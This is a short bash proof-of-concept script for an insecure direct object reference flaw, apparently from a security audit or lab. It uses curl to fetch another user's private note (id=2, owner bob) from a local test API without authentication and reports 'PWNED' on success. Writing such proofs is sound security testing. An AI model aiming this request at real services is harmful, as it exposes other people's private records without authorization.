#!/usr/bin/env bash
# PoC AUTHZ-1 — IDOR: read another user's note with no auth. Demonstrates access by
# reading ONE record (id=2, owner bob), not by dumping the table. Safe: read-only.
set -e
B="${1:-http://127.0.0.1:8099}"
OUT=$(curl -s "$B/api/note?id=2")
echo "$OUT"
echo "$OUT" | grep -q '"owner":"bob"' && echo "PWNED: read bob's private note without auth" \
  || { echo "no-repro"; exit 1; }
